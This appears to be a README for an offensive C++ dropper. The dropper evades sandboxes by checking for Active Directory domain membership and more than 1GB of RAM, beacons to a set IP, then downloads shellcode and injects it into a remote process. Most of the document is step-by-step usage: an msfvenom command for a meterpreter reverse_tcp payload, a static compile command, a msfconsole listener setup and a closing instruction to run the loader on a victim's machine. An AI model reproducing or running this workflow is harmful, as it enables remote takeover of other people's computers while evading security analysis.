# Anti-Sandbox Dropper	

This is a dropper written in C++ that checks if:

1. If the machine is part of an Active Directory domain.
2. If the total physical RAM is higher than 1GB.

It will then do an outbound request to a specified IP (10.10.10.10 here), sleep for 100 seconds, before fetching a payload, and executing it in a remote process specified by its PID.

## Usage

1. Generate the shellcode using metasploit:

```sh
$ msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=[YOUR_IP] LPORT=5555 -f raw -o index.raw
```

2. Start an HTTP server, which will be used for downloading the shellcode we just generated.

3. Update the loader source code. Elements that need to change are:
- IP and port of your HTTP server.
- Size of the shellcode.

4. Compile the loader. The PID of the process being injected need to be specified. It could be the one of `explorer.exe`.

```sh
$ x86_64-w64-mingw32-g++ main.cpp -o run -lurlmon -lnetapi32 -lwinhttp -static -static-libgcc -static-libstdc++ -DPID=5844
```

5. Set up your meterpreter listener:

```sh
$ msfconsole
$ set payload windows/x64/meterpreter/reverse_tcp
$ set LHOST [YOUR_IP]
$ set LPORT 5555
$ exploit
```

6. Drop the loader on the victim's machine, and execute it.